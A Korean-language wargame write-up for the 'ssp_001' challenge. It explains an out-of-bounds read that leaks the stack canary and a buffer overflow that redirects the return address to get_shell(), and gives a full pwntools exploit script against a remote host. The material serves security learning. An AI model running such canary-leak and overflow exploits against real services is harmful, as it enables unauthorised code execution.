---
title: "ssp_001"
date: 2026-12-02
summary: "ssp_001 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-02
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/ssp_001-429830f66e3d801cad58fbf42fcfdf50
---
# Structure
![get_shell()](4299a43209.png)
쉘을 실행하는 함수가 있다.
![print_box()](79490dbfa4.png)
인덱스에 해당하는 바이트를 출력한다.
![menu()](8106a52bfe.png)
메뉴 목록을 출력한다.
![main()](dcb9b0422a.png)
프로그램을 실행하면 menu() 함수를 출력하고, F를 입력하면 box 변수에 문자열을 입력받는다.<br>P를 입력하면 정수를 입력받고 print_box() 함수를 출력하는데, 해당 함수는 box 변수에서 인덱스 접근으로 해당하는 바이트를 16진수로 출력한다.<br>E를 입력하면 작성할 name 길이를 입력받고, 해당 길이만큼 read로 문자열을 읽어 name 변수에 저장한다.
![checksec](967f20b4df.png)
PIE를 제외한 보호 기법들이 걸려있다.
# Vuln
위 프로그램은 인덱스에 해당하는 바이트를 입력 받을때, 인덱스를 검사하지 않아 oob가 발생한다.
get_shell() 함수로 리턴 값을 조작하면 쉘을 얻을 수 있고, oob를 통해 카나리를 릭하여 우회할 수 있다.
# Exploit
![case ‘P’ in c](ab80ced87d.png)
![disas case ‘P’](c5820763ed.png)
P를 입력했을 때 작동하는 어셈블리로, 위 코드와 비교해보면 box의 위치를 알 수 있는데, print_box의 첫 번째 인자, `<+232>` 라인을 보면 box 변수는 \[ebp-0x88\]에 위치한 것을 알 수 있다.
![case ‘E’ in c](dea3789915.png)
![disas case ‘E’](0b8c0352f3.png)
위는 E를 입력헀을 때 작동하며 name도 마찬가지로 read() 함수의 인자와 비교해보면 `<+302>`에 name의 위치는 \[ebp-0x48\]임을 알 수 있다.
![](58926b0783.png)
이제 스택을 조회하여 실제로 카나리가 해당 위치에 있는지 확인을 해보자.
main() 함수에 선언된 모든 변수들은 값을 넣지 않아 ebp(0xffffd658) 위에 4바이트만 값이 있어야 한다.<br>하지만 ebp 위에 값이 있는 4바이트가 2개가 있는 것을 확인할 수 있다. 왜 그럴까?
![main() prologue](33c42b7a04.png)
main() 함수 프롤로그에서 변수 공간을 만들기 전에 edi를 push한다.
edi는 calling convention에 언급된 callee-saved 레지스터이기 때문이다.<br>함수 호출 시 덮어써도 되는 레지스터가 있고 안 되는 레지스터가 있는데, edi는 덮어쓸 수 없기에 스택에 push 후 변수 공간을 만든다.
```python
from pwn import *

context.arch = 'i386'

# p = process('./ssp_001')
p = remote(HOST, PORT)
e = ELF('./ssp_001/ssp_001')

get_shell = p32(e.symbols['get_shell'])
canary = b''

def leak(idx):
    p.sendlineafter(b'> ', b'P')
    p.sendlineafter(b'index : ', str(idx).encode())
    p.recvuntil(b'is : ')
    return int(p.recvline().strip(), 16)

for i in range(128, 132):
    canary += bytes([leak(i)])

payload = (b'A'*0x40) + canary + (b'A' * 8) + get_shell

p.sendlineafter(b'> ', b'E')
p.sendlineafter(b'Size : ', b'1000')
p.sendlineafter(b'Name : ', payload)
p.interactive()
```
따라서 카나리 위치는 ebp 오프셋(0x88)에 -4가 아닌 -8로 계산하여 인덱스로 카나리를 릭하고, 앞 버퍼와 edi 값에도 패딩 후 릭한 카나리와 get_shell 주소를 return 위치에 넣어서 코드를 실행하면
<empty-block/>
<empty-block/>
<empty-block/>
<empty-block/>
# Notes
카나리 관련 익스 시에 함수 프롤로그에 더 추가되는 스택이 있는지 확인한다.
C언어에 선언되는 변수 순으로 스택에 쌓이지 않기 때문에 해당 변수를 사용하는 코드에 디스어셈블로 확인을 해보자.
<empty-block/>
